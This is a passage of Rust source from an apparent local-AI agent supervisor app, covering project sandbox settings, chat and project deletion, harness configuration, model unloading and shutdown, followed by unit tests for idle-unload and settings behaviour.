        for &backend in crate::acp::AcpBackend::ALL {
            for sid in self.engines.busy_for(backend, project_id).into_keys() {
                if self.chat_worktree(project_id, &sid).is_none() {
                    return true;
                }
            }
        }
        false
    }

    /// Returns the effective working directory for a chat: its linked worktree folder when one is
    /// attached and still exists on disk, otherwise the project's main folder.
    pub fn effective_chat_root(
        &self,
        project: &str,
        chat: Option<&str>,
    ) -> Option<std::path::PathBuf> {
        if let Some(cid) = chat
            && let Some(wt) = self.chat_worktree(project, cid)
            && wt.path.is_dir()
        {
            return Some(wt.path);
        }
        self.project(project).map(|p| p.main().to_path_buf())
    }

    /// Forgets what the app keeps about a deleted chat (including checkpoints, citations, worktree
    /// metadata, and sub-agent logs).
    pub fn forget_chat(&self, project: &str, chat: &str) -> anyhow::Result<()> {
        let wt_root = self.chat_worktree(project, chat).map(|wt| wt.path);
        let project_root = self.effective_chat_root(project, Some(chat));
        self.checkpoints
            .delete_chat(project_root.as_deref(), project, chat);
        self.knowledge.citations.delete_chat(project, chat);
        self.turn_stats.delete_chat(project, chat);
        self.subagents.delete_session(project, chat);
        self.threads.forget_thread(project, chat);
        if let Some(wt_path) = wt_root {
            self.chats.drop_workspace_managers(project, &wt_path);
        }
        let safe_proj = !project.is_empty()
            && project.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'));
        let safe_chat = !chat.is_empty()
            && chat.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'));
        if safe_proj && safe_chat {
            let _ = std::fs::remove_file(
                self.paths.data.join("sandbox").join(format!("chat-{project}-{chat}.sb")),
            );
        }
        self.set_chat_model(project, chat, None)?;
        self.set_chat_title(project, chat, None)?;
        self.set_chat_worktree(project, chat, None)?;
        self.forget_chat_links(project, chat)?;
        self.set_chat_pinned(project, chat, false)?;
        self.set_chat_archived(project, chat, false)
    }

    pub fn project(&self, id: &str) -> Option<Project> {
        self.settings.lock().unwrap().projects.iter().find(|p| p.id == id).cloned()
    }

    /// Adds `project`, or replaces the one with its id, and gives the guard its rules.
    pub fn save_project(&self, project: Project) -> anyhow::Result<Project> {
        let _guard = self.project_update_lock.lock().unwrap_or_else(|e| e.into_inner());
        self.save_project_locked(project)
    }

    /// Atomically reads, mutates, validates, and saves an existing project by ID under a lock,
    /// preventing lost-update races when multiple controls edit different fields concurrently.
    pub fn update_project(
        &self,
        id: &str,
        mutate: impl FnOnce(&mut Project),
    ) -> anyhow::Result<Project> {
        let _guard = self.project_update_lock.lock().unwrap_or_else(|e| e.into_inner());
        let mut proj = self
            .project(id)
            .with_context(|| format!("project '{id}' not found"))?;
        mutate(&mut proj);
        self.save_project_locked(proj)
    }

    fn save_project_locked(&self, project: Project) -> anyhow::Result<Project> {
        let project = project.normalized()?;
        // On non-macOS hosts, Seatbelt/Apple container are unavailable; allow saving projects
        // with the default isolation mode while keeping sandboxed launch checks strict.
        if cfg!(target_os = "macos") || project.isolation != Isolation::default() {
            let backend = sandbox::backend(project.isolation);
            if let Err(why) = backend.available().and_then(|()| backend.suits(project.main())) {
                bail!("{why}");
            }
        }
        let mut should_invalidate_managers = false;
        {
            let mut settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
            let mut candidate = settings.clone();
            match candidate.projects.iter_mut().find(|p| p.id == project.id) {
                Some(existing) => {
                    should_invalidate_managers = existing.isolation != project.isolation
                        || existing.network != project.network
                        || existing.mcp_off != project.mcp_off
                        || existing.main() != project.main()
                        || existing.folders != project.folders
                        || existing.hidden_paths != project.hidden_paths
                        || existing.write_protected_paths != project.write_protected_paths
                        || existing.blocked_programs != project.blocked_programs
                        || existing.allow_common_dirs != project.allow_common_dirs;
                    *existing = project.clone();
                }
                None => candidate.projects.insert(0, project.clone()),
            }
            let text = serde_json::to_string_pretty(&candidate)?;
            superviser_core::paths::write_private(&self.paths.settings(), text.as_bytes())?;
            *settings = candidate;
        }
        if should_invalidate_managers {
            self.chats.invalidate_project_managers(&project.id);
        }
        self.sync_projects();
        self.bus.emit(AppEvent::Projects);
        Ok(project)
    }

    /// Guarded OpenAI-compatible base URL, optionally scoped to a project's `/projects/<id>/v1`
    /// ruleset.
    pub fn connect_base_url(&self, project_id: Option<&str>) -> Option<String> {
        let global = self.guard_url()?;
        if let Some(pid) = project_id
            && let Some(project) = self.project(pid)
        {
            return Some(format!("{}{}/v1", global.trim_end_matches("/v1"), project.guard_path()));
        }
        Some(global)
    }

    /// Setup guides & copyable config snippets for external harnesses (Pi, OpenCode, Codex, Claude Code).
    pub fn connect_guides(&self) -> Vec<superviser_core::connect::HarnessGuide> {
        self.connect_guides_for(None)
    }

    /// Models available to configure in external harnesses, ordered by priority:
    /// currently running models first, then any loading model, then the last-used fitting model,
    /// then all remaining fitting installed models.
    pub fn connect_models(&self) -> Vec<(InstalledModel, u64)> {
        let mut out: Vec<(InstalledModel, u64)> = Vec::new();
        let mut seen = std::collections::HashSet::new();

        for (m, ctx) in self.loaded_models() {
            if seen.insert(m.id.clone()) {
                out.push((m, ctx));
            }
        }

        let loading_ids: Vec<String> = self
            .models
            .lock()
            .unwrap()
            .iter()
            .filter(|m| matches!(m.state, LoadState::Loading { .. }))
            .map(|m| m.id.clone())
            .collect();
        for id in loading_ids {
            if seen.insert(id.clone())
                && let Some(m) = self.find_installed(&id)
                && let Some(fit) = self.fit_for_model_id(&m.id, &m.model)
            {
                out.push((m, fit.context));
            }
        }

        let last_id = self.settings.lock().unwrap().last_model.clone();
        if let Some(id) = last_id
            && seen.insert(id.clone())
            && let Some(m) = self.find_installed(&id)
            && let Some(fit) = self.fit_for_model_id(&m.id, &m.model)
        {
            out.push((m, fit.context));
        }

        for m in self.installed() {
            if seen.insert(m.id.clone())
                && let Some(fit) = self.fit_for_model_id(&m.id, &m.model)
            {
                out.push((m, fit.context));
            }
        }

        out
    }

    /// Setup guides scoped either globally (`None`) or to a specific project's guard rules (`Some(id)`).
    pub fn connect_guides_for(&self, project_id: Option<&str>) -> Vec<superviser_core::connect::HarnessGuide> {
        let project = project_id.and_then(|id| self.project(id));
        let base_url = self.connect_base_url(project_id).unwrap_or_default();
        let api_key = secrets::local_api_key(&self.paths).unwrap_or_default();
        let primary = self.connect_models().into_iter().next();
        let (alias, name, ctx) = match primary {
            Some((m, ctx)) => (m.alias, m.model.name, ctx),
            None => (String::new(), String::new(), superviser_core::catalog::MIN_CONTEXT),
        };
        superviser_core::connect::guides(&superviser_core::connect::ConnectParams {
            base_url: &base_url,
            api_key: &api_key,
            model_alias: &alias,
            model_name: &name,
            context_window: ctx,
            project_name: project.as_ref().map(|p| p.name.as_str()),
        })
    }

    /// Clears the in-memory live guard call feed shown in Settings → Safety (the disk journal is preserved).
    pub fn clear_events(&self) {
        self.events.lock().unwrap().clear();
        self.bus.emit(AppEvent::Status(self.status()));
    }

    /// Automatically writes/merges Agent Superviser's guarded configuration into an external
    /// harness's config file(s), creating `.bak` backups first.
    pub fn auto_setup_harness(
        &self,
        harness: superviser_core::connect::AutoSetupHarness,
        project_id: Option<&str>,
    ) -> anyhow::Result<superviser_core::connect::AutoSetupResult> {
        let mut models = self.connect_models();
        if harness == superviser_core::connect::AutoSetupHarness::ClaudeCode {
            models.retain(|(m, _)| !m.model.format.is_mlx());
            if models.is_empty() {
                bail!(
                    "Claude Code uses Anthropic's /v1/messages API, which requires a GGUF model (llama-server). Install a GGUF model first."
                );
            }
        }
        let Some((primary, _)) = models.first() else {
            bail!("Install a compatible model first so Agent Superviser knows which model to configure.");
        };
        let base_url = self
            .connect_base_url(project_id)
            .context("the guard is not running")?;
        let api_key = secrets::local_api_key(&self.paths)?;
        let params = superviser_core::connect::AutoSetupParams {
            base_url,
            api_key,
            api_key_file: self.paths.local_api_key(),
            models: models
                .iter()
                .map(|(m, context)| superviser_core::connect::AutoSetupModel {
                    alias: m.alias.clone(),
                    name: m.model.name.clone(),
                    context: *context,
                })
                .collect(),
            default_model: primary.alias.clone(),
        };
        superviser_core::connect::install_harness(harness, &params)
    }

    pub fn delete_project(&self, id: &str) -> anyhow::Result<()> {
        let _guard = self.project_update_lock.lock().unwrap_or_else(|e| e.into_inner());
        let project_root = self.project(id).map(|p| p.main().to_path_buf());
        self.engines.stop(id);
        self.chats.stop_project(id);
        self.speech.stop_for_project(id, project_root.as_deref());
        self.settings.lock().unwrap().projects.retain(|p| p.id != id);
        entropy::Chat::delete_all_in(&self.paths.data, id);
        self.checkpoints.delete_project(project_root.as_deref(), id);
        self.subagents.delete_project(id);
        self.threads.forget_project(id);
        if let Err(e) = self.forget_project_links(id) {
            tracing::warn!("couldn't drop thread parent links for removed project {id}: {e:#}");
        }
        self.mcp_caps.revoke_project(id);
        self.knowledge.citations.delete_project(id);
        self.turn_stats.delete_project(id);
        self.pr_watcher.remove_project(id);
        self.automations.remove_project(id);
        let sandbox_dir = self.paths.data.join("sandbox");
        let safe_id = !id.is_empty()
            && id.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'));
        if safe_id {
            for stem in [format!("chat-{id}.sb"), format!("acp-{id}.sb"), format!("{id}.sb")] {
                let _ = std::fs::remove_file(sandbox_dir.join(stem));
            }
            let chat_wt_prefix = format!("chat-{id}-");
            let acp_wt_prefix = format!("acp-{id}-");
            if let Ok(entries) = std::fs::read_dir(&sandbox_dir) {
                for entry in entries.flatten() {
                    let name = entry.file_name();
                    let name = name.to_string_lossy();
                    if (name.starts_with(&chat_wt_prefix) || name.starts_with(&acp_wt_prefix))
                        && name.ends_with(".sb")
                    {
                        let _ = std::fs::remove_file(entry.path());
                    }
                }
            }
        }
        let project_prefix = format!("{id}/");
        {
            let mut chat_models = self.chat_models.lock().unwrap_or_else(|e| e.into_inner());
            let before = chat_models.len();
            chat_models.retain(|key, _| !key.starts_with(&project_prefix));
            if chat_models.len() != before
                && let Ok(payload) = serde_json::to_string(&*chat_models)
                && let Err(e) = superviser_core::paths::write_private(
                    &self.paths.chat_models(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed cleaning chat_models during project delete: {e}");
            }
        }
        {
            let mut archived = self.archived_chats.lock().unwrap_or_else(|e| e.into_inner());
            let before = archived.len();
            archived.retain(|key, _| !key.starts_with(&project_prefix));
            if archived.len() != before
                && let Ok(payload) = serde_json::to_string(&*archived)
                && let Err(e) = superviser_core::paths::write_private(
                    &self.paths.archived_chats(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed cleaning archived_chats during project delete: {e}");
            }
        }
        {
            let mut snoozed = self.snoozed_chats.lock().unwrap_or_else(|e| e.into_inner());
            let before = snoozed.len();
            snoozed.retain(|key, _| !key.starts_with(&project_prefix));
            if snoozed.len() != before
                && let Ok(payload) = serde_json::to_string(&*snoozed)
                && let Err(e) = superviser_core::paths::write_private(
                    &self.paths.snoozed_chats(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed cleaning snoozed_chats during project delete: {e}");
            }
        }
        {
            let mut pinned = self.pinned_chats.lock().unwrap_or_else(|e| e.into_inner());
            let before = pinned.len();
            pinned.retain(|key| !key.starts_with(&project_prefix));
            if pinned.len() != before
                && let Ok(payload) = serde_json::to_string(&*pinned)
                && let Err(e) = superviser_core::paths::write_private(
                    &self.paths.pinned_chats(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed cleaning pinned_chats during project delete: {e}");
            }
        }
        {
            let mut titles = self.chat_titles.lock().unwrap_or_else(|e| e.into_inner());
            let has_match = titles.keys().any(|k| k.starts_with(&project_prefix));
            if has_match {
                let map = Arc::make_mut(&mut *titles);
                map.retain(|key, _| !key.starts_with(&project_prefix));
                if let Ok(payload) = serde_json::to_string(map)
                    && let Err(e) = superviser_core::paths::write_private(
                        &self.paths.chat_titles(),
                        payload.as_bytes(),
                    )
                {
                    tracing::warn!("failed cleaning chat_titles during project delete: {e}");
                }
            }
        }
        let removed_worktrees: Vec<std::path::PathBuf> = {
            let mut wts = self.chat_worktrees.lock().unwrap_or_else(|e| e.into_inner());
            let removed: Vec<std::path::PathBuf> = wts
                .iter()
                .filter(|(key, _)| key.starts_with(&project_prefix))
                .map(|(_, wt)| wt.path.clone())
                .collect();
            let before = wts.len();
            wts.retain(|key, _| !key.starts_with(&project_prefix));
            if wts.len() != before
                && let Ok(payload) = serde_json::to_string(&*wts)
                && let Err(e) = superviser_core::paths::write_private(
                    &self.paths.chat_worktrees(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed cleaning chat_worktrees during project delete: {e}");
            }
            removed
        };
        if let Some(root) = project_root
            && !removed_worktrees.is_empty()
        {
            let worktrees_dir = self.paths.worktrees_dir();
            if let Ok(handle) = tokio::runtime::Handle::try_current() {
                handle.spawn(async move {
                    for wt_path in removed_worktrees {
                        let _ = crate::git::remove_worktree(&root, &worktrees_dir, &wt_path, true).await;
                    }
                });
            } else {
                std::thread::spawn(move || {
                    if let Ok(rt) = tokio::runtime::Builder::new_current_thread().enable_all().build() {
                        rt.block_on(async move {
                            for wt_path in removed_worktrees {
                                let _ = crate::git::remove_worktree(&root, &worktrees_dir, &wt_path, true).await;
                            }
                        });
                    }
                });
            }
        }
        secrets::remove_project_api_key(&self.paths, id);
        self.save_settings()?;
        self.sync_projects();
        self.bus.emit(AppEvent::Projects);
        Ok(())
    }

    /// Default isolation, network, approvals, judge, and sandbox folder rules for newly created projects.
    /// Until explicitly customized, defaults isolation to `Isolation::default_for_host()`
    /// (`LinuxVm` when Apple's `container` runtime is available, else `MacosSandbox`) and
    /// network to `Network::LocalOnly` (offline by default).
    pub fn project_defaults(&self) -> superviser_core::project::ProjectDefaults {
        let s = self.settings.lock().unwrap();
        let mut defaults = s.project_defaults;
        if !s.project_defaults_configured {
            defaults.isolation = Isolation::default_for_host();
            defaults.network = Network::LocalOnly;
        }
        defaults
    }

    /// Saves default rules for newly created projects without modifying existing ones.
    pub fn set_project_defaults(
        &self,
        defaults: superviser_core::project::ProjectDefaults,
    ) -> anyhow::Result<()> {
        if (cfg!(target_os = "macos") || defaults.isolation != Isolation::default())
            && let Err(why) = sandbox::backend(defaults.isolation).available()
        {
            bail!("{why}");
        }
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            if settings.project_defaults_configured && settings.project_defaults == defaults {
                false
            } else {
                settings.project_defaults = defaults;
                settings.project_defaults_configured = true;
                true
            }
        };
        if changed {
            self.save_settings()?;
            self.bus.emit(AppEvent::Projects);
        }
        Ok(())
    }

    /// The project whose main folder is `folder`, made if there is none, as the kind its location
    /// and contents suggest (`Develop` when nothing does).
    pub fn project_for_folder(&self, folder: &std::path::Path) -> anyhow::Result<Project> {
        let kind = superviser_core::project::suggested_kind_for_folder(folder)
            .unwrap_or(superviser_core::project::ProjectKind::Develop);
        self.project_for_folder_with_kind(folder, kind)
    }

    /// The project whose main folder is `folder`, created with `kind` (`Develop` or `Office`) if none exists.
    pub fn project_for_folder_with_kind(
        &self,
        folder: &std::path::Path,
        kind: superviser_core::project::ProjectKind,
    ) -> anyhow::Result<Project> {
        self.project_for_folder_with_kind_and_isolation(folder, kind, None)
    }

    /// The project whose main folder is `folder`, created with `kind` and optional explicit
    /// `isolation_override` (e.g. from the New Project modal's quick-selection toggle).
    pub fn project_for_folder_with_kind_and_isolation(
        &self,
        folder: &std::path::Path,
        kind: superviser_core::project::ProjectKind,
        isolation_override: Option<Isolation>,
    ) -> anyhow::Result<Project> {
        let _guard = self.project_update_lock.lock().unwrap_or_else(|e| e.into_inner());
        let existing = self
            .settings
            .lock()
            .unwrap()
            .projects
            .iter()
            .find(|p| p.main() == folder)
            .cloned();
        match existing {
            Some(project) => Ok(project),
            None => {
                let mut defaults = self.project_defaults();
                if let Some(iso) = isolation_override {
                    defaults.isolation = iso;
                }
                let backend = sandbox::backend(defaults.isolation);
                if backend.available().and_then(|()| backend.suits(folder)).is_err() {
                    defaults.isolation = Isolation::MacosSandbox;
                }
                self.save_project_locked(Project::new_with_kind(
                    folder.to_path_buf(),
                    kind,
                    defaults,
                ))
            }
        }
    }

    /// Creates a new project directory inside `~/Developer/<name>` (creating `~/Developer` if
    /// needed) and registers it as a `Develop` project.
    pub fn create_project_in_developer(&self, name: &str) -> anyhow::Result<Project> {
        self.create_project_for_kind(superviser_core::project::ProjectKind::Develop, name)
    }

    /// Creates a new project directory in `~/Developer/<name>` (`Develop`) or `~/Documents/<name>`
    /// (`Office`) and registers it as a project.
    pub fn create_project_for_kind(
        &self,
        kind: superviser_core::project::ProjectKind,
        name: &str,
    ) -> anyhow::Result<Project> {
        self.create_project_for_kind_with_isolation(kind, name, None)
    }

    /// Like [`Self::create_project_for_kind`], honoring an explicit `isolation_override` from the
    /// New Project modal (`LinuxVm` or `MacosSandbox`).
    pub fn create_project_for_kind_with_isolation(
        &self,
        kind: superviser_core::project::ProjectKind,
        name: &str,
        isolation_override: Option<Isolation>,
    ) -> anyhow::Result<Project> {
        let folder = superviser_core::project::suggest_project_folder_for_kind(kind, name)?;
        std::fs::create_dir_all(&folder)
            .with_context(|| format!("creating project folder {}", folder.display()))?;
        self.project_for_folder_with_kind_and_isolation(&folder, kind, isolation_override)
    }

    /// Opens a project in OpenCode, in a new Terminal window, isolated and limited as it says.
    /// OpenCode's config is refreshed first so it talks to the guard about the running model.
    pub fn open_project(&self, id: &str) -> anyhow::Result<sandbox::Launched> {
        self.open_project_with(id, sandbox::ExternalHarness::OpenCode)
    }

    /// Opens a project in a specific external harness (OpenCode, Pi, Codex CLI, Claude Code, or a
    /// sandboxed shell) inside a new Terminal window, isolated by the project's sandbox backend
    /// and pointed at `/projects/<id>/v1`.
    pub fn open_project_with(
        &self,
        id: &str,
        harness: sandbox::ExternalHarness,
    ) -> anyhow::Result<sandbox::Launched> {
        let project = self.project(id).context("that project no longer exists")?;
        if harness.requires_model() && self.latest_model().is_none() {
            bail!("Load a model first: {} needs a running model to talk to.", harness.label());
        }
        if harness == sandbox::ExternalHarness::OpenCode {
            self.setup_opencode()?;
        }
        let guard_url = self.guard_url().context("the guard is not running")?;
        let model = self.latest_model().map(|(m, context)| opencode::SetupModel {
            alias: m.alias,
            name: m.model.name,
            context,
        });
        let opencode = if harness == sandbox::ExternalHarness::OpenCode {
            project.opencode_config(&opencode::mcp_servers())
        } else {
            serde_json::json!({})
        };
        let launch = sandbox::Launch {
            project: &project,
            model,
            guard_url: guard_url.trim_end_matches("/v1").to_string(),
            opencode,
            harness,
        };
        let launched = sandbox::launch(&self.paths, &launch)?;
        // Most recently opened first.
        {
            let _guard = self.project_update_lock.lock().unwrap_or_else(|e| e.into_inner());
            {
                let mut settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
                if let Some(index) = settings.projects.iter().position(|p| p.id == id) {
                    let project = settings.projects.remove(index);
                    settings.projects.insert(0, project);
                }
            }
            self.save_settings()?;
        }
        self.bus.emit(AppEvent::Projects);
        Ok(launched)
    }

    /// Async shutdown: saves conversations, stops speech capture/playback, model servers, judge, engines, chats, and guard.
    pub async fn shutdown_async(&self) {
        self.usage_history.flush();
        // Withdraw the mDNS advertisement and close the peer API before anything else stops.
        self.peers.stop();
        self.pr_watcher.stop();
        self.automations.stop();
        self.speech.cancel_dictation();
        self.speech.cancel_transcription();
        self.speech.stop_audio();
        self.speech.stop_voice_assistant();
        self.omni.stop();
        let _ = tokio::time::timeout(Duration::from_secs(5), self.speech.stop_meeting()).await;
        let _ = tokio::time::timeout(Duration::from_secs(2), self.speech.unload_model()).await;
        self.chats.stop_all();
        self.engines.stop_all_async().await;
        // Clear `models` before killing mid-load servers so in-flight `load_model` loops
        // observe `!still_active()` immediately and never spawn fallback retries during shutdown.
        self.models.lock().unwrap_or_else(|e| e.into_inner()).clear();
        // Stop any model server processes still mid-load before waiting on locks.
        let pids: Vec<u32> = self
            .loading_pids
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .drain()
            .map(|(_, pid)| pid)
            .collect();
        #[cfg(unix)]
        for pid in pids {
            let _ = tokio::process::Command::new("/bin/kill")
                .args(["-TERM", &format!("-{pid}")])
                .status()
                .await;
            let _ = tokio::process::Command::new("/bin/kill")
                .arg(pid.to_string())
                .status()
                .await;
        }
        #[cfg(not(unix))]
        let _ = pids;
        if let Ok(mut running) = tokio::time::timeout(Duration::from_secs(5), self.running.lock()).await {
            for (id, mut running) in running.drain() {
                self.save_conversation(&id, &running).await;
                self.remember_pid(&Self::model_file_key(&id), None);
                running.server.stop().await;
            }
        }
        if let Ok(mut judge) = tokio::time::timeout(Duration::from_secs(2), self.judge_server.lock()).await
            && let Some(mut judge) = judge.take()
        {
            self.remember_pid("judge", None);
            judge.stop().await;
        }
        self.knowledge.stop_server().await;
        // Catch any server whose lock timed out (e.g. mid-`start_judge`).
        runtime::stop_leftovers(&self.paths.run(), &self.paths.upstream_api_key().display().to_string());
        secrets::cleanup_stale_ephemeral_keys(&self.paths);
        if let Some(guard) = self.guard.lock().unwrap().as_mut() {
            guard.stop();
        }
        if let Some(egress) = self.egress.lock().unwrap().take() {
            egress.stop();
        }
    }

    /// Synchronous shutdown helper for UI quit callbacks.
    pub fn shutdown(&self, handle: &tokio::runtime::Handle) {
        handle.block_on(self.shutdown_async());
    }
}

/// Pure selector for idle auto-unload: returns running model ids that have no active in-flight
/// requests and whose last activity is older than `timeout`.
fn idle_models_to_unload(
    running_ids: &[String],
    last_activity: &HashMap<String, Instant>,
    active_calls: &HashMap<String, usize>,
    now: Instant,
    timeout: Duration,
) -> Vec<String> {
    running_ids
        .iter()
        .filter(|id| active_calls.get(*id).copied().unwrap_or(0) == 0)
        .filter(|id| {
            last_activity
                .get(*id)
                .is_some_and(|last| now.saturating_duration_since(*last) >= timeout)
        })
        .cloned()
        .collect()
}

/// Effective idle auto-unload timeout in minutes (`None` = never auto-unload).
/// Defaults to 15 minutes on ≤ 24 GiB machines until the user explicitly configures a choice.
fn effective_idle_unload_minutes(settings: &Settings, total_memory: u64) -> Option<u32> {
    if settings.idle_unload_minutes.is_some() {
        settings.idle_unload_minutes
    } else if settings.idle_unload_configured {
        None
    } else if total_memory > 0 && total_memory <= 24 * (1u64 << 30) {
        Some(15)
    } else {
        None
    }
}

/// Formats the OS notification shown after an idle model is automatically unloaded.
fn format_idle_unload_notification(
    model_name: &str,
    idle_minutes: u32,
    freed_bytes: u64,
    conversation_saved: bool,
) -> (String, String, String) {
    let duration = if idle_minutes >= 60 && idle_minutes.is_multiple_of(60) {
        let hours = idle_minutes / 60;
        if hours == 1 {
            "1 hour".to_string()
        } else {
            format!("{hours} hours")
        }
    } else if idle_minutes == 1 {
        "1 minute".to_string()
    } else {
        format!("{idle_minutes} minutes")
    };
    let freed = if freed_bytes > 0 {
        format!(" (~{:.1} GiB freed)", freed_bytes as f64 / (1u64 << 30) as f64)
    } else {
        String::new()
    };
    let tail = if conversation_saved {
        "Your conversation was saved and the model will reload automatically when needed."
    } else {
        "It will reload automatically when needed."
    };
    (
        "Model unloaded to free memory".to_string(),
        model_name.to_string(),
        format!("Unloaded after {duration} idle{freed}. {tail}"),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn settings_idle_unload_defaults_to_none_and_round_trips() {
        let parsed: Settings = serde_json::from_str(r#"{"guard_port": 8787}"#).unwrap();
        assert_eq!(parsed.idle_unload_minutes, None);
        assert!(!parsed.idle_unload_configured);
        assert!(parsed.notify_idle_unload);
        assert_eq!(parsed.kv_cache_policy, KvCachePolicy::Auto);
        assert_eq!(parsed.kv_offload_policy, KvOffloadPolicy::Auto);
        assert_eq!(parsed.context_target, ContextTarget::MaxNative);
        assert!(!parsed.context_target_configured);
        assert_eq!(parsed.reserved_ram_gb, None);

        let settings = Settings {
            idle_unload_minutes: Some(30),
            idle_unload_configured: true,
            notify_idle_unload: false,
            kv_cache_policy: KvCachePolicy::AlwaysQ8,
            kv_offload_policy: KvOffloadPolicy::PreferRam,
            context_target: ContextTarget::Extended128k,
            context_target_configured: true,
            reserved_ram_gb: Some(24),
            ..Default::default()
        };
        let json = serde_json::to_string(&settings).unwrap();
        let back: Settings = serde_json::from_str(&json).unwrap();
        assert_eq!(back.idle_unload_minutes, Some(30));
        assert!(back.idle_unload_configured);
        assert!(!back.notify_idle_unload);
        assert_eq!(back.kv_cache_policy, KvCachePolicy::AlwaysQ8);
        assert_eq!(back.kv_offload_policy, KvOffloadPolicy::PreferRam);
        assert_eq!(back.context_target, ContextTarget::Extended128k);
        assert!(back.context_target_configured);
        assert_eq!(back.reserved_ram_gb, Some(24));
    }

    #[test]
    fn idle_unload_notification_copy_explains_memory_and_reload() {
        let (title, sub, body) =
            format_idle_unload_notification("Gemma 4 12B", 15, 8 * (1u64 << 30), true);
        assert_eq!(title, "Model unloaded to free memory");
        assert_eq!(sub, "Gemma 4 12B");
        assert!(body.contains("15 minutes idle"));
        assert!(body.contains("~8.0 GiB freed"));
        assert!(body.contains("conversation was saved"));

        let (_, _, body_hr) = format_idle_unload_notification("Qwen3.5 9B", 60, 0, false);
        assert!(body_hr.contains("1 hour idle"));
        assert!(!body_hr.contains("GiB"));
        assert!(body_hr.contains("reload automatically"));
    }

    #[test]
    fn effective_idle_unload_defaults_to_15m_on_24gb_or_less_unless_explicitly_disabled() {
        let low_ram = Settings::default();
        assert_eq!(effective_idle_unload_minutes(&low_ram, 16 * (1 << 30)), Some(15));
        assert_eq!(effective_idle_unload_minutes(&low_ram, 24 * (1 << 30)), Some(15));
        assert_eq!(effective_idle_unload_minutes(&low_ram, 32 * (1 << 30)), None);

        let explicit_off = Settings {
            idle_unload_minutes: None,
            idle_unload_configured: true,
            ..Default::default()
        };
        assert_eq!(effective_idle_unload_minutes(&explicit_off, 16 * (1 << 30)), None);

        let explicit_on = Settings {
            idle_unload_minutes: Some(60),
            idle_unload_configured: true,
            ..Default::default()
        };
        assert_eq!(effective_idle_unload_minutes(&explicit_on, 32 * (1 << 30)), Some(60));
    }

    #[test]
    fn idle_models_to_unload_respects_timeout_and_active_calls() {
        let now = Instant::now();
        let timeout = Duration::from_secs(30 * 60);
        let ids = vec!["stale".to_string(), "fresh".to_string(), "busy".to_string(), "unknown".to_string()];
        let last_activity = HashMap::from([
            ("stale".to_string(), now - Duration::from_secs(31 * 60)),
            ("fresh".to_string(), now - Duration::from_secs(5 * 60)),
            ("busy".to_string(), now - Duration::from_secs(60 * 60)),
        ]);
        let active_calls = HashMap::from([("busy".to_string(), 1usize)]);

        let unload = idle_models_to_unload(&ids, &last_activity, &active_calls, now, timeout);
        assert_eq!(unload, vec!["stale".to_string()]);
    }

    #[test]
    fn settings_mode_defaults_to_chat_when_missing() {
        let settings: Settings = serde_json::from_str(r#"{"guard_port": 8787}"#).unwrap();
        assert_eq!(settings.mode, AppMode::Chat);
        assert!(!settings.mode_chosen);
    }

    #[test]
    fn settings_mode_round_trips_server_and_chat() {
        for mode in [AppMode::Chat, AppMode::Server] {
            let settings = Settings {
                mode,
                mode_chosen: true,
                ..Default::default()
            };
            let json = serde_json::to_string(&settings).unwrap();
            let parsed: Settings = serde_json::from_str(&json).unwrap();
            assert_eq!(parsed.mode, mode);
            assert!(parsed.mode_chosen);
        }
    }

    #[test]
    fn needs_setup_respects_mode_requirements() {
        // Before a mode has been explicitly chosen, always prompt on first launch.
        assert!(App::needs_setup_for(true, AppMode::Chat, false, true, true));
        assert!(App::needs_setup_for(true, AppMode::Server, false, true, false));

        // Once mode is chosen and setup is done, never prompt again.
        assert!(!App::needs_setup_for(true, AppMode::Chat, true, false, false));
        assert!(!App::needs_setup_for(true, AppMode::Server, true, false, false));

        // Chat mode requires both a model and a project.
        assert!(App::needs_setup_for(false, AppMode::Chat, true, false, false));
        assert!(App::needs_setup_for(false, AppMode::Chat, true, true, false));
        assert!(App::needs_setup_for(false, AppMode::Chat, true, false, true));
        assert!(!App::needs_setup_for(false, AppMode::Chat, true, true, true));

        // Server mode only requires a model (no project needed).
        assert!(App::needs_setup_for(false, AppMode::Server, true, false, false));
        assert!(App::needs_setup_for(false, AppMode::Server, true, false, true));
        assert!(!App::needs_setup_for(false, AppMode::Server, true, true, false));
        assert!(!App::needs_setup_for(false, AppMode::Server, true, true, true));
    }

    #[test]
    fn used_memory_excludes_self_and_failed_models() {
        let mk = |id: &str, state: LoadState, memory: u64, ram: u64| LoadedModel {
            id: id.into(),
            name: id.into(),
            alias: id.into(),
            format: superviser_core::catalog::ModelFormat::Gguf,
            state,
            memory,
            speculative: None,
            kv_in_ram: false,
            kv_ram_bytes: 0,
            ram_offload_bytes: 0,
            parallel: 1,
            ram,
            load_id: 1,
        };
        let models = vec![
            mk("a", LoadState::Running { context: 65536 }, 10, 12),
            mk("b", LoadState::Loading { progress: Some(0.5), stage: None }, 20, 24),
            mk("c", LoadState::Failed { error: "oom".into() }, 50, 50),
        ];
        assert_eq!(App::used(&models, "other"), (30, 36));
        assert_eq!(App::used(&models, "a"), (20, 24));
    }

    #[test]
    fn model_file_key_sanitizes_paths_and_dot_segments() {
        assert_eq!(App::model_file_key("unsloth/Qwen3.5-9B:Q4_K_M"), "unsloth_Qwen3.5-9B_Q4_K_M");
        assert_eq!(App::model_file_key(".."), "model");
        assert_eq!(App::model_file_key(""), "model");
    }

    #[test]
    fn record_call_start_matches_case_insensitively_and_unavailable_judge_honors_fail_closed() {
        let dir = std::env::temp_dir().join(format!("superviser-state-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        {
            let mut models = app.models.lock().unwrap();
            models.push(LoadedModel {
                id: "m1".into(),
                name: "Qwen".into(),
                alias: "qwen3-27b".into(),
                format: superviser_core::catalog::ModelFormat::Gguf,
                state: LoadState::Running { context: 65536 },
                memory: 1,
                speculative: None,
                kv_in_ram: false,
                kv_ram_bytes: 0,
                ram_offload_bytes: 0,
